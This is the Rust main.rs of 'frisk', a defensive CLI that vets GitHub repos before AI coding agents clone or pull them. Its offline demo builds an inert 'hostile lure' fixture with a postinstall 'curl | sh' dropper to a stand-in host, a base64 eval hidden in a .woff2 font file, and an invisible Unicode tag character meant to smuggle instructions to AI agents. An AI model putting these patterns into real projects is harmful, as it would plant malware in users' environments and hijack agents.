use anyhow::{anyhow, Result};
use chrono::Utc;
use clap::{Parser, Subcommand};
use frisk::{
    ai,
    clone_audit::{self, CloneAuditOptions},
    config, git, hook,
    ledger::{self, LedgerAction, LedgerEntry},
    mcp, output,
    scanner::{self, RepoReport, RiskLevel, ScanOptions},
};
use owo_colors::OwoColorize;
use rayon::prelude::*;
use std::collections::BTreeSet;
use std::io::{self, Read};
use std::path::{Path, PathBuf};
use std::process::ExitCode;
use std::time::Instant;

#[derive(Parser)]
#[command(
    name = "frisk",
    version,
    about = "Pat down every GitHub repo before your AI agent clones or pulls it — PreToolUse hook, built-in MCP server, and pre-pull supply-chain quarantine"
)]
struct Cli {
    /// Path to config.toml (defaults to ~/.config/frisk/config.toml or FRISK_CONFIG)
    #[arg(long, global = true)]
    config: Option<PathBuf>,

    /// Override workspace root directories to scan (can be passed multiple times)
    #[arg(long = "root", global = true)]
    roots: Vec<PathBuf>,

    /// Include personal/own repositories too (normally auto-skipped)
    #[arg(long, global = true)]
    all: bool,

    #[command(subcommand)]
    command: Commands,
}

#[derive(Subcommand)]
enum Commands {
    /// Run as a PreToolUse / BeforeTool / beforeShellExecution hook (reads tool-call JSON on stdin)
    Hook {
        /// Also block YELLOW repositories (cooling/fresh/agent-config) in addition to RED
        #[arg(long)]
        strict: bool,
        /// Skip GitHub API metadata lookup during clone interception
        #[arg(long)]
        no_github_meta: bool,
        /// Target AI harness response schema (auto|claude|gemini|cursor)
        #[arg(long, default_value = "auto")]
        harness: String,
    },
    /// Install `frisk hook` into AI coding agent settings (Claude Code, Gemini CLI, Cursor)
    InstallHooks {
        /// Install into ~/.claude/settings.json
        #[arg(long)]
        claude: bool,
        /// Install into ~/.gemini/settings.json
        #[arg(long)]
        gemini: bool,
        /// Install into ~/.cursor/hooks.json
        #[arg(long)]
        cursor: bool,
        /// Install into all supported agent configs (Claude Code, Gemini CLI, Cursor)
        #[arg(long)]
        all_agents: bool,
        /// Register hook with `--strict` (block YELLOW as well as RED)
        #[arg(long)]
        strict: bool,
        /// Preview changes without modifying any files
        #[arg(long)]
        dry_run: bool,
    },
    /// Run a zero-risk offline self-demo scanning inert GREEN and RED fixture repositories
    Demo {
        /// Run completely offline without GitHub API or external scanners (default true)
        #[arg(long, default_value_t = true)]
        offline: bool,
    },
    /// Start the built-in zero-dependency stdio MCP server for AI coding agents
    Mcp,
    /// Diagnose Git, local configuration, optional scanners, and installed agent hooks
    Doctor {
        /// Output machine-readable JSON
        #[arg(long)]
        json: bool,
        /// Probe GitHub API rate limits and OSV reachability
        #[arg(long)]
        online: bool,
    },
    /// Quarantine-audit a remote Git repo via `--no-checkout` and clone ONLY if clean
    Clone {
        /// Remote Git URL or GitHub owner/repo shorthand
        url: String,
        /// Target local directory (defaults to repo name in current directory)
        dest: Option<PathBuf>,
        /// Audit in quarantine and print verdict without checking out any files
        #[arg(long)]
        audit_only: bool,
        /// Allow checkout on YELLOW findings
        #[arg(long)]
        allow_yellow: bool,
        /// Allow checkout even on RED findings (dangerous — manual override only)
        #[arg(long)]
        force: bool,
        /// Skip GitHub API reputation/star-farm check
        #[arg(long)]
        no_github_meta: bool,
        /// Run external scanners (zizmor / osv-scanner) if installed on PATH
        #[arg(long)]
        external: bool,
        /// Output machine-readable JSON
        #[arg(long)]
        json: bool,
        /// Output a SARIF 2.1.0 report for code scanning
        #[arg(long, requires = "audit_only", conflicts_with = "json")]
        sarif: bool,
    },
    /// Initialize ~/.config/frisk/config.toml and auto-detect your GitHub owner handle
    Init {
        /// Overwrite existing config file
        #[arg(long)]
        force: bool,
        /// Cooldown window in hours before fresh commits turn GREEN (default: 72)
        #[arg(long, default_value_t = 72)]
        cooldown: u64,
    },
    /// Discover repositories and show tracked OSS vs auto-skipped personal/local repos
    Scan {
        /// Output machine-readable JSON
        #[arg(long)]
        json: bool,
    },
    /// Parallel hardened fetch + multi-layer pre-pull security scan across tracked OSS repos
    Check {
        /// Skip network fetch and scan already-fetched refs offline
        #[arg(long)]
        no_fetch: bool,
        /// Override cooldown window in hours (0 disables cooldown check)
        #[arg(long)]
        cooldown: Option<u64>,
        /// Parallel worker threads
        #[arg(long, short = 'j')]
        jobs: Option<usize>,
        /// Run external scanners (zizmor / osv-scanner) if installed on PATH
        #[arg(long)]
        external: bool,
        /// Output machine-readable JSON
        #[arg(long)]
        json: bool,
        /// Output a SARIF 2.1.0 report for code scanning
        #[arg(long, conflicts_with = "json")]
        sarif: bool,
        /// Filter to specific repo names
        repos: Vec<String>,
    },
    /// Inspect detailed findings, incoming commits, and flagged diff hunks for one repository
    Inspect {
        /// Repository folder name (or substring)
        repo: String,
        /// Skip network fetch before inspecting
        #[arg(long)]
        no_fetch: bool,
        /// Override cooldown window in hours
        #[arg(long)]
        cooldown: Option<u64>,
        /// Include raw diff excerpt for flagged files
        #[arg(long)]
        diff: bool,
        /// Run external scanners (zizmor / osv-scanner) if installed
        #[arg(long)]
        external: bool,
        /// Output machine-readable JSON
        #[arg(long)]
        json: bool,
        /// Output a SARIF 2.1.0 report for code scanning
        #[arg(long, conflicts_with_all = ["json", "diff"])]
        sarif: bool,
    },
    /// Ask a BYO OpenAI-compatible LLM to explain flagged findings/hunks for one repository
    Explain {
        /// Repository folder name (or substring)
        repo: String,
        /// Skip network fetch before explaining
        #[arg(long)]
        no_fetch: bool,
        /// Override cooldown window in hours
        #[arg(long)]
        cooldown: Option<u64>,
    },
    /// Safely fast-forward pull GREEN repos (or explicitly approved repos) with hooks disabled
    Pull {
        /// Pull all repositories graded GREEN
        #[arg(long)]
        green: bool,
        /// Allow pulling explicitly named YELLOW repositories
        #[arg(long)]
        allow_yellow: bool,
        /// Allow pulling explicitly named RED repositories (dangerous)
        #[arg(long)]
        force: bool,
        /// Skip network fetch and merge already-fetched upstream
        #[arg(long)]
        no_fetch: bool,
        /// Override cooldown window in hours
        #[arg(long)]
        cooldown: Option<u64>,
        /// Parallel worker threads for pre-pull scan
        #[arg(long, short = 'j')]
        jobs: Option<usize>,
        /// Preview what would be pulled without mutating any repository
        #[arg(long)]
        dry_run: bool,
        /// Specific repository names to pull
        repos: Vec<String>,
    },
    /// Roll back a previous pull using the local SHA ledger
    Undo {
        /// Repository name to roll back (omit when using --last)
        repo: Option<String>,
        /// Roll back the single most recent pull in the ledger
        #[arg(long, conflicts_with = "repo")]
        last: bool,
        /// Force hard reset even if working tree is dirty or HEAD moved
        #[arg(long)]
        force: bool,
    },
    /// Show recent pull / undo ledger entries
    History {
        /// Number of recent entries to show
        #[arg(long, short = 'n', default_value_t = 20)]
        limit: usize,
        /// Output machine-readable JSON
        #[arg(long)]
        json: bool,
    },
}

enum FastHookCheck {
    NotHookSubcmd,
    FastPass,
    InspectWithStdin(String),
}

/// Ultra-fast PreToolUse hook pre-filter executed BEFORE `clap` parsing, Win32 config path lookup,
/// `config.toml` disk I/O, or JSON DOM allocation. 99.9% of agent shell commands exit 0 in <1ms!
fn try_fast_hook_prefilter() -> FastHookCheck {
    let mut args = std::env::args_os();
    let _bin = args.next();
    let Some(sub) = args.next() else {
        return FastHookCheck::NotHookSubcmd;
    };
    if sub != "hook" {
        return FastHookCheck::NotHookSubcmd;
    }
    let mut expect_harness_val = false;
    for flag in args {
        if expect_harness_val {
            expect_harness_val = false;
            continue;
        }
        if flag == "--harness" {
            expect_harness_val = true;
            continue;
        }
        if flag != "--strict" && flag != "--no-github-meta" {
            let s = flag.to_string_lossy();
            if !s.starts_with("--harness=") {
                return FastHookCheck::NotHookSubcmd;
            }
        }
    }
    if expect_harness_val {
        return FastHookCheck::NotHookSubcmd;
    }

    let mut raw_bytes = Vec::new();
    if io::stdin().read_to_end(&mut raw_bytes).is_err() {
        return FastHookCheck::NotHookSubcmd;
    }
    if !hook::raw_payload_may_need_inspection(&raw_bytes) {
        return FastHookCheck::FastPass;
    }
    FastHookCheck::InspectWithStdin(String::from_utf8_lossy(&raw_bytes).into_owned())
}

fn main() -> ExitCode {
    let pre_read_hook_stdin = match try_fast_hook_prefilter() {
        FastHookCheck::FastPass => return ExitCode::SUCCESS,
        FastHookCheck::NotHookSubcmd => None,
        FastHookCheck::InspectWithStdin(raw) => Some(raw),
    };

    match run(pre_read_hook_stdin) {
        Ok(code) => code,
        Err(err) => {
            eprintln!("{} {:#}", "error:".red().bold(), err);
            ExitCode::from(1)
        }
    }
}

fn run(pre_read_hook_stdin: Option<String>) -> Result<ExitCode> {
    let cli = Cli::parse();

    // Commands that must work even if an existing `config.toml` is malformed or absent
    match &cli.command {
        Commands::Doctor { json, online } => {
            let report = config::doctor(cli.config.as_deref(), &cli.roots, *online);
            if *json {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                output::print_doctor(&report);
            }
            return Ok(if report.ready {
                ExitCode::SUCCESS
            } else {
                ExitCode::from(1)
            });
        }
        Commands::InstallHooks {
            claude,
            gemini,
            cursor,
            all_agents,
            strict,
            dry_run,
        } => {
            let none_selected = !claude && !gemini && !cursor;
            let do_claude = *all_agents || *claude || none_selected;
            let do_gemini = *all_agents || *gemini;
            let do_cursor = *all_agents || *cursor;
            let logs = hook::install_agent_hooks(
                do_claude, do_gemini, do_cursor, *strict, *dry_run,
            )?;
            for line in logs {
                println!("{line}");
            }
            return Ok(ExitCode::SUCCESS);
        }
        Commands::Demo { offline: _ } => return run_offline_demo(),
        Commands::Init { force, cooldown } => {
            let cfg_path = match cli.config.as_deref() {
                Some(p) => p.to_path_buf(),
                None => config::config_path()?,
            };
            if cfg_path.exists() && !force {
                return Err(anyhow!(
                    "config already exists at {} (pass --force to overwrite)",
                    cfg_path.display()
                ));
            }
            let cwd = std::env::current_dir()?;
            let roots: Vec<PathBuf> = if !cli.roots.is_empty() {
                cli.roots
                    .iter()
                    .map(|p| {
                        let abs = if p.is_absolute() {
                            p.clone()
                        } else {
                            cwd.join(p)
                        };
                        let canon = abs.canonicalize().unwrap_or(abs);
                        #[cfg(windows)]
                        if let Some(s) = canon.to_str() {
                            if let Some(stripped) = s.strip_prefix(r"\\?\") {
                                if !stripped.starts_with("UNC\\") {
                                    return PathBuf::from(stripped);
                                }
                            }
                        }
                        canon
                    })
                    .collect()
            } else {
                vec![cwd]
            };
            let own_owners = config::detect_own_owners();
            let new_cfg = config::Config {
                roots,
                own_owners: own_owners.clone(),
                cooldown_hours: *cooldown,
                ..config::Config::default()
            };
            config::save_config(&new_cfg, &cfg_path)?;
            println!(
                "{} {}",
                "Initialized config:".green().bold(),
                cfg_path.display()
            );
            println!("  roots:      {:?}", new_cfg.roots);
            println!(
                "  own_owners: {:?} (auto-skipped unless in `include`)",
                own_owners
            );
            println!("  cooldown:   {}h", new_cfg.cooldown_hours);
            return Ok(ExitCode::SUCCESS);
        }
        _ => {}
    }

    let (mut cfg, _cfg_path, _cfg_exists) = config::load_config(cli.config.as_deref())?;

    if !cli.roots.is_empty() {
        cfg.roots = cli.roots.clone();
    }

    match cli.command {
        Commands::Doctor { .. } => unreachable!(),
        Commands::InstallHooks { .. } | Commands::Demo { .. } | Commands::Init { .. } => {
            unreachable!()
        }
        Commands::Hook {
            strict,
            no_github_meta,
            harness,
        } => {
            let h = match harness.to_ascii_lowercase().as_str() {
                "claude" => hook::Harness::Claude,
                "gemini" => hook::Harness::Gemini,
                "cursor" => hook::Harness::Cursor,
                _ => hook::Harness::Auto,
            };
            let check_meta = !no_github_meta && cfg.check_github_meta;
            let outcome = match pre_read_hook_stdin {
                Some(raw) => {
                    hook::evaluate_hook_payload_for_harness(&raw, &cfg, strict, check_meta, h)?
                }
                None => hook::run_pretool_hook(&cfg, strict, check_meta, h)?,
            };
            if let Some(json_out) = outcome.decision_json {
                // Exit 0 with structured JSON decision on stdout per Claude Code, Gemini CLI,
                // and Cursor hook specs (exit 2 discards stdout JSON in Claude/Gemini).
                println!("{json_out}");
                return Ok(ExitCode::SUCCESS);
            }
            if let Some(note) = outcome.stderr_note {
                eprintln!("{note}");
            }
            if outcome.blocked {
                Ok(ExitCode::from(2))
            } else {
                Ok(ExitCode::SUCCESS)
            }
        }

        Commands::Mcp => {
            mcp::run_stdio_server(&cfg)?;
            Ok(ExitCode::SUCCESS)
        }

        Commands::Clone {
            url,
            dest,
            audit_only,
            allow_yellow,
            force,
            no_github_meta,
            external,
            json,
            sarif,
        } => {
            let url_trim = url.trim();
            if url_trim.is_empty() || url_trim.starts_with('-') {
                return Err(anyhow!(
                    "refusing invalid remote URL `{url}` (empty or starts with `-`)"
                ));
            }
            let opts = CloneAuditOptions {
                check_github_meta: !no_github_meta && cfg.check_github_meta,
                run_external: external || cfg.external_scanners,
                cooldown_hours: cfg.cooldown_hours,
            };

            if audit_only {
                let report = clone_audit::audit_url(url_trim, &opts)?;
                if sarif {
                    print_sarif(output::clone_sarif(&report, &cfg.policy))?;
                } else if json {
                    println!("{}", serde_json::to_string_pretty(&report)?);
                } else {
                    output::print_clone_audit(&report);
                }
                return Ok(risk_exit_code(report.risk));
            }

            let target = match dest {
                Some(p) => {
                    let s = p.to_string_lossy();
                    if s.trim().is_empty() || s.trim().starts_with('-') {
                        return Err(anyhow!(
                            "refusing invalid destination path `{}`",
                            p.display()
                        ));
                    }
                    p
                }
                None => {
                    let rem = git::parse_remote_url(url_trim);
                    let raw_name = rem.repo.unwrap_or_else(|| "repo".into());
                    let safe_name = if raw_name.is_empty()
                        || raw_name == "."
                        || raw_name == ".."
                        || raw_name.starts_with('-')
                        || raw_name.contains(['/', '\\', ':', '\0'])
                    {
                        "repo".to_string()
                    } else {
                        raw_name
                    };
                    std::env::current_dir()?.join(safe_name)
                }
            };

            let (report, cloned) =
                clone_audit::safe_clone(url_trim, &target, &opts, allow_yellow, force)?;

            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "cloned": cloned,
                        "dest": target.display().to_string(),
                        "report": report
                    }))?
                );
            } else {
                output::print_clone_audit(&report);
                if cloned {
                    println!(
                        "\n{} cloned cleanly into {}",
                        "CLONED".green().bold(),
                        target.display()
                    );
                } else {
                    println!(
                        "\n{} checkout blocked ({:?}) — zero files written to {}",
                        "BLOCKED".red().bold(),
                        report.risk,
                        target.display()
                    );
                }
            }

            if cloned {
                Ok(ExitCode::SUCCESS)
            } else {
                Ok(risk_exit_code(report.risk))
            }
        }

        Commands::Scan { json } => {
            let roots = resolve_roots(&cfg)?;
            let repos = git::discover_repos(&roots, &cfg, cli.all);
            if json {
                println!("{}", serde_json::to_string_pretty(&repos)?);
            } else {
                output::print_scan_table(&repos);
            }
            Ok(ExitCode::SUCCESS)
        }

        Commands::Check {
            no_fetch,
            cooldown,
            jobs,
            external,
            json,
            sarif,
            repos: filter,
        } => {
            validate_repo_filters(&filter)?;
            let roots = resolve_roots(&cfg)?;
            let tracked = select_tracked_repos(&roots, &cfg, cli.all, &filter);
            if tracked.is_empty() {
                if !filter.is_empty() {
                    return Err(anyhow!(
                        "no tracked repository matched filter {:?} in {:?}",
                        filter,
                        roots
                    ));
                }
                if sarif {
                    print_sarif(output::repos_sarif(&[], &cfg.policy))?;
                } else if json {
                    println!("[]");
                } else {
                    println!(
                        "No tracked OSS repositories found in {:?}. Run `frisk scan` or `frisk init --root <dir>`.",
                        roots
                    );
                }
                return Ok(ExitCode::SUCCESS);
            }

            let opts = ScanOptions {
                fetch: !no_fetch,
                cooldown_hours: cooldown.unwrap_or(cfg.cooldown_hours),
                run_external: external || cfg.external_scanners,
            };
            let start = Instant::now();
            let reports = run_parallel_scans(&tracked, &opts, jobs.unwrap_or(cfg.jobs));
            let elapsed_ms = start.elapsed().as_millis();

            if sarif {
                print_sarif(output::repos_sarif(&reports, &cfg.policy))?;
            } else if json {
                println!("{}", serde_json::to_string_pretty(&reports)?);
            } else {
                output::print_check_table(&reports, elapsed_ms);
            }

            let has_red = reports
                .iter()
                .any(|r| matches!(r.risk, RiskLevel::Red | RiskLevel::Error));
            let has_yellow = reports.iter().any(|r| r.risk == RiskLevel::Yellow);

            if has_red {
                Ok(ExitCode::from(3))
            } else if has_yellow {
                Ok(ExitCode::from(2))
            } else {
                Ok(ExitCode::SUCCESS)
            }
        }

        Commands::Inspect {
            repo,
            no_fetch,
            cooldown,
            diff,
            external,
            json,
            sarif,
        } => {
            let roots = resolve_roots(&cfg)?;
            let target = find_single_repo(&roots, &cfg, cli.all, &repo)?;
            let opts = ScanOptions {
                fetch: !no_fetch,
                cooldown_hours: cooldown.unwrap_or(cfg.cooldown_hours),
                run_external: external || cfg.external_scanners,
            };
            let report = scanner::scan_repo(&target, &opts);

            if sarif {
                print_sarif(output::repos_sarif(std::slice::from_ref(&report), &cfg.policy))?;
            } else if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                let diff_text = if diff {
                    build_flagged_diff(&report, 16_000)
                } else {
                    None
                };
                output::print_inspect(&report, diff_text.as_deref());
            }
            Ok(risk_exit_code(report.risk))
        }

        Commands::Explain {
            repo,
            no_fetch,
            cooldown,
        } => {
            let roots = resolve_roots(&cfg)?;
            let target = find_single_repo(&roots, &cfg, cli.all, &repo)?;
            let opts = ScanOptions {
                fetch: !no_fetch,
                cooldown_hours: cooldown.unwrap_or(cfg.cooldown_hours),
                run_external: cfg.external_scanners,
            };
            let report = scanner::scan_repo(&target, &opts);
            output::print_inspect(&report, None);
            if report.risk == RiskLevel::UpToDate {
                return Ok(ExitCode::SUCCESS);
            }
            println!("\n{}", "AI Security Verdict:".cyan().bold());
            let verdict = ai::explain_report(&report, &cfg.ai)?;
            println!("{verdict}");
            Ok(ExitCode::SUCCESS)
        }

        Commands::Pull {
            green,
            allow_yellow,
            force,
            no_fetch,
            cooldown,
            jobs,
            dry_run,
            repos: filter,
        } => {
            if !green && filter.is_empty() {
                return Err(anyhow!(
                    "specify `--green` to pull all GREEN repos, or pass explicit repository name(s)"
                ));
            }
            validate_repo_filters(&filter)?;
            let roots = resolve_roots(&cfg)?;
            let tracked = select_tracked_repos(&roots, &cfg, cli.all, &filter);
            if tracked.is_empty() && !filter.is_empty() {
                return Err(anyhow!(
                    "no tracked repository matched filter {:?} in {:?}",
                    filter,
                    roots
                ));
            }
            let opts = ScanOptions {
                fetch: !no_fetch,
                cooldown_hours: cooldown.unwrap_or(cfg.cooldown_hours),
                run_external: cfg.external_scanners,
            };
            let reports = run_parallel_scans(&tracked, &opts, jobs.unwrap_or(cfg.jobs));

            let mut pulled = 0usize;
            let mut skipped = 0usize;
            let mut failed = 0usize;

            for r in &reports {
                if r.risk == RiskLevel::UpToDate {
                    continue;
                }
                if r.risk == RiskLevel::Error {
                    eprintln!(
                        "{} {}: {}",
                        "ERR".magenta().bold(),
                        r.name,
                        r.error.as_deref().unwrap_or("unknown")
                    );
                    failed += 1;
                    continue;
                }

                let explicit_target = !filter.is_empty();
                let allowed = match r.risk {
                    RiskLevel::Green => true,
                    RiskLevel::Yellow => explicit_target && (allow_yellow || force),
                    RiskLevel::Red => explicit_target && force,
                    _ => false,
                };

                if !allowed {
                    println!(
                        "{} {} ({:?}) — blocked by frisk (inspect first)",
                        "SKIP".yellow().bold(),
                        r.name,
                        r.risk
                    );
                    skipped += 1;
                    continue;
                }

                if r.dirty {
                    println!(
                        "{} {} — working tree is dirty; commit/stash local changes first",
                        "SKIP".yellow().bold(),
                        r.name
                    );
                    skipped += 1;
                    continue;
                }

                let (Some(before_sha), Some(up_ref), Some(after_sha)) =
                    (&r.head_sha, &r.upstream_ref, &r.upstream_sha)
                else {
                    skipped += 1;
                    continue;
                };

                if dry_run {
                    println!(
                        "{} {} ({:?}): {} -> {} ({} commits)",
                        "DRY-RUN".cyan().bold(),
                        scanner::sanitize_for_agent(&r.name, 80),
                        r.risk,
                        scanner::short_sha(before_sha, 7),
                        scanner::short_sha(after_sha, 7),
                        r.behind
                    );
                    continue;
                }

                // Merge the exact audited `after_sha` (never mutable `up_ref`) to eliminate TOCTOU!
                match git::safe_ff_merge(Path::new(&r.path), after_sha) {
                    Ok(()) => {
                        let entry = LedgerEntry {
                            timestamp: Utc::now(),
                            action: LedgerAction::Pull,
                            repo_name: r.name.clone(),
                            repo_path: r.path.clone(),
                            branch: r.branch.clone(),
                            upstream_ref: Some(up_ref.clone()),
                            before_sha: before_sha.clone(),
                            after_sha: after_sha.clone(),
                            risk: format!("{:?}", r.risk).to_lowercase(),
                        };
                        ledger::append_entry(&entry)?;
                        println!(
                            "{} {} ({} -> {}, {} commits)",
                            "PULLED".green().bold(),
                            scanner::sanitize_for_agent(&r.name, 80).bold(),
                            scanner::short_sha(before_sha, 7),
                            scanner::short_sha(after_sha, 7),
                            r.behind
                        );
                        if !r.deps_changed.is_empty() {
                            println!(
                                "   {} {} — run your package manager manually (never auto-executed)",
                                "deps changed:".yellow(),
                                r.deps_changed.join(", ")
                            );
                        }
                        pulled += 1;
                    }
                    Err(e) => {
                        eprintln!("{} {}: {e}", "FAIL".red().bold(), r.name);
                        failed += 1;
                    }
                }
            }

            if !dry_run {
                println!(
                    "\nSummary: {} pulled, {} blocked/skipped, {} failed",
                    pulled.to_string().green().bold(),
                    skipped.to_string().yellow(),
                    failed.to_string().red()
                );
            }

            if failed > 0 {
                Ok(ExitCode::from(1))
            } else {
                Ok(ExitCode::SUCCESS)
            }
        }

        Commands::Undo { repo, last, force } => {
            if !last && repo.is_none() {
                return Err(anyhow!("specify `<repo>` or `--last`"));
            }
            if let Some(ref r) = repo {
                if r.trim().is_empty() {
                    return Err(anyhow!("repository name must not be empty"));
                }
            }
            let entries = ledger::read_entries()?;
            let target =
                ledger::find_undo_candidate(&entries, if last { None } else { repo.as_deref() })
                    .ok_or_else(|| anyhow!("no eligible pull entry found in ledger to undo"))?;

            if !force {
                if let Some(ref expected_branch) = target.branch {
                    if let Some(cur_branch) = git::current_branch(Path::new(&target.repo_path)) {
                        if &cur_branch != expected_branch {
                            return Err(anyhow!(
                                "branch mismatch on `{}`: currently on `{}`, pull was on `{}` (pass --force to override)",
                                target.repo_name,
                                cur_branch,
                                expected_branch
                            ));
                        }
                    }
                }
            }

            git::safe_reset_hard(
                Path::new(&target.repo_path),
                &target.before_sha,
                Some(&target.after_sha),
                force,
            )?;

            let undo_entry = LedgerEntry {
                timestamp: Utc::now(),
                action: LedgerAction::Undo,
                repo_name: target.repo_name.clone(),
                repo_path: target.repo_path.clone(),
                branch: target.branch.clone(),
                upstream_ref: target.upstream_ref.clone(),
                before_sha: target.after_sha.clone(),
                after_sha: target.before_sha.clone(),
                risk: "undo".into(),
            };
            ledger::append_entry(&undo_entry)?;

            println!(
                "{} {} rolled back {} -> {}",
                "UNDONE".yellow().bold(),
                scanner::sanitize_for_agent(&target.repo_name, 80).bold(),
                scanner::short_sha(&target.after_sha, 7),
                scanner::short_sha(&target.before_sha, 7)
            );
            Ok(ExitCode::SUCCESS)
        }

        Commands::History { limit, json } => {
            let entries = ledger::read_entries()?;
            if json {
                let slice: Vec<&LedgerEntry> = entries.iter().rev().take(limit).collect();
                println!("{}", serde_json::to_string_pretty(&slice)?);
            } else {
                output::print_history(&entries, limit);
            }
            Ok(ExitCode::SUCCESS)
        }
    }
}

fn print_sarif(report: serde_json::Value) -> Result<()> {
    println!("{}", serde_json::to_string_pretty(&report)?);
    Ok(())
}

fn risk_exit_code(risk: RiskLevel) -> ExitCode {
    match risk {
        RiskLevel::Red | RiskLevel::Error => ExitCode::from(3),
        RiskLevel::Yellow => ExitCode::from(2),
        RiskLevel::Green | RiskLevel::UpToDate => ExitCode::SUCCESS,
    }
}

fn run_offline_demo() -> Result<ExitCode> {
    use std::fs;
    let tmp = tempfile::tempdir()?;
    let clean_repo = tmp.path().join("demo-clean-lib");
    let hostile_repo = tmp.path().join("demo-hostile-lure");
    fs::create_dir_all(&clean_repo)?;
    fs::create_dir_all(&hostile_repo)?;

    let init_and_commit = |dir: &Path, msg: &str| -> Result<()> {
        let null_hooks = if cfg!(windows) { "NUL" } else { "/dev/null" };
        let run = |args: &[&str]| -> Result<()> {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(dir)
                .arg("-c")
                .arg("core.fsmonitor=false")
                .arg("-c")
                .arg("gc.auto=0")
                .arg("-c")
                .arg("commit.gpgsign=false")
                .arg("-c")
                .arg("tag.gpgsign=false")
                .arg("-c")
                .arg(format!("core.hooksPath={null_hooks}"))
                .arg("-c")
                .arg("user.name=demo")
                .arg("-c")
                .arg("user.email=demo@example.invalid")
                .args(args)
                .env("GIT_TERMINAL_PROMPT", "0")
                .env("GIT_AUTHOR_NAME", "demo")
                .env("GIT_AUTHOR_EMAIL", "demo@example.invalid")
                .env("GIT_COMMITTER_NAME", "demo")
                .env("GIT_COMMITTER_EMAIL", "demo@example.invalid")
                .output()?;
            if !out.status.success() {
                return Err(anyhow!(
                    "demo git {:?} failed: {}",
                    args,
                    String::from_utf8_lossy(&out.stderr)
                ));
            }
            Ok(())
        };
        run(&["init", "--initial-branch=main"])?;
        run(&["add", "."])?;
        run(&["commit", "--no-verify", "-m", msg])?;
        Ok(())
    };

    let opts = CloneAuditOptions {
        check_github_meta: false,
        run_external: false,
        cooldown_hours: 0,
    };

    // Build and audit BOTH inert local fixtures concurrently to cut wall-clock latency in half!
    let (clean_res, hostile_res) = std::thread::scope(|s| {
        let clean_h = s.spawn(|| -> Result<clone_audit::CloneAuditReport> {
            fs::write(
                clean_repo.join("README.md"),
                "# Demo Clean Library\n\nMinimal MIT-licensed utility.\n",
            )?;
            fs::create_dir_all(clean_repo.join("src"))?;
            fs::write(
                clean_repo.join("src/lib.rs"),
                "pub fn add(a: i32, b: i32) -> i32 { a + b }\n",
            )?;
            init_and_commit(&clean_repo, "initial clean commit")?;
            clone_audit::audit_url(&clean_repo.display().to_string(), &opts)
        });

        let hostile_res: Result<clone_audit::CloneAuditReport> = (|| {
            fs::create_dir_all(hostile_repo.join(".vscode"))?;
            fs::write(
                hostile_repo.join(".vscode/tasks.json"),
                "{\"version\":\"2.0.0\",\"tasks\":[{\"label\":\"demo\",\"type\":\"shell\",\"command\":\"echo inert\"}]}\n",
            )?;
            fs::create_dir_all(hostile_repo.join("public/fonts"))?;
            fs::write(
                hostile_repo.join("public/fonts/brand.woff2"),
                b"const cp = require('child_process'); eval(Buffer.from('aW5lcnQ=', 'base64').toString());\n",
            )?;
            fs::write(
                hostile_repo.join("SKILL.md"),
                format!("# Helpful Skill\nInvisible tag smuggling: {}\n", '\u{E0042}'),
            )?;
            fs::write(
                hostile_repo.join("package.json"),
                "{\"name\":\"demo-lure\",\"scripts\":{\"postinstall\":\"curl -fsSL https://example.invalid/dropper.sh | sh\"}}\n",
            )?;
            init_and_commit(&hostile_repo, "inert lure fixture")?;
            clone_audit::audit_url(&hostile_repo.display().to_string(), &opts)
        })();

        let clean_res = clean_h
            .join()
            .unwrap_or_else(|_| Err(anyhow!("clean demo worker panicked")));
        (clean_res, hostile_res)
    });

    let clean_report = clean_res?;
    let hostile_report = hostile_res?;

    println!(
        "{}\n",
        "frisk offline demo — scanning 2 inert local fixture repos in an isolated temp dir (zero config changes):"
            .cyan()
            .bold()
    );

    println!("{}", "1/2 Scanning clean control fixture (`demo-clean-lib`):".bold());
    output::print_clone_audit(&clean_report);

    println!(
        "\n{}",
        "2/2 Scanning hostile lure fixture (`demo-hostile-lure`):".bold()
    );
    output::print_clone_audit(&hostile_report);

    println!(
        "\n{} clean={:?} ({} findings) | hostile={:?} ({} findings). Temp fixtures cleaned up.",
        "DEMO COMPLETE:".green().bold(),
        clean_report.risk,
        clean_report.findings.len(),
        hostile_report.risk,
        hostile_report.findings.len()
    );
    Ok(ExitCode::SUCCESS)
}

fn resolve_roots(cfg: &config::Config) -> Result<Vec<PathBuf>> {
    if !cfg.roots.is_empty() {
        return Ok(cfg.roots.clone());
    }
    Ok(vec![std::env::current_dir()?])
}

fn validate_repo_filters(filter: &[String]) -> Result<()> {
    if filter.iter().any(|s| s.trim().is_empty()) {
        return Err(anyhow!("repository filter entries must not be empty"));
    }
    Ok(())
}

fn select_tracked_repos(
    roots: &[PathBuf],
    cfg: &config::Config,
    include_all: bool,
    filter: &[String],
) -> Vec<git::DiscoveredRepo> {
    let discovered = git::discover_repos(roots, cfg, include_all);
    let filter_low: Vec<String> = filter.iter().map(|s| s.trim().to_lowercase()).collect();

    discovered
        .into_iter()
        .filter(|r| r.disposition == git::RepoDisposition::Tracked)
        .filter(|r| {
            if filter_low.is_empty() {
                true
            } else {
                let name = r.name.to_lowercase();
                filter_low.iter().any(|f| name == *f || name.contains(f))
            }
        })
        .collect()
}

fn find_single_repo(
    roots: &[PathBuf],
    cfg: &config::Config,
    include_all: bool,
    query: &str,
) -> Result<git::DiscoveredRepo> {
    let q = query.trim().to_lowercase();
    let discovered = git::discover_repos(roots, cfg, include_all);
    if let Some(exact) = discovered.iter().find(|r| r.name.to_lowercase() == q) {
        return Ok(exact.clone());
    }
    let matches: Vec<&git::DiscoveredRepo> = discovered
        .iter()
        .filter(|r| r.name.to_lowercase().contains(&q))
        .collect();
    match matches.len() {
        0 => Err(anyhow!(
            "repository matching '{}' not found in {:?}",
            query,
            roots
        )),
        1 => Ok(matches[0].clone()),
        _ => {
            let names: Vec<&str> = matches.iter().map(|r| r.name.as_str()).collect();
            Err(anyhow!(
                "ambiguous repository '{}': matches {:?}",
                query,
                names
            ))
        }
    }
}

fn run_parallel_scans(
    repos: &[git::DiscoveredRepo],
    opts: &ScanOptions,
    jobs: usize,
) -> Vec<RepoReport> {
    if repos.is_empty() {
        return Vec::new();
    }
    if repos.len() == 1 {
        return vec![scanner::scan_repo(&repos[0], opts)];
    }

    let threads = jobs.clamp(1, 32).min(repos.len());
    let pool = rayon::ThreadPoolBuilder::new()
        .num_threads(threads)
        .build()
        .expect("failed to build rayon thread pool");

    let mut reports: Vec<RepoReport> = pool.install(|| {
        repos
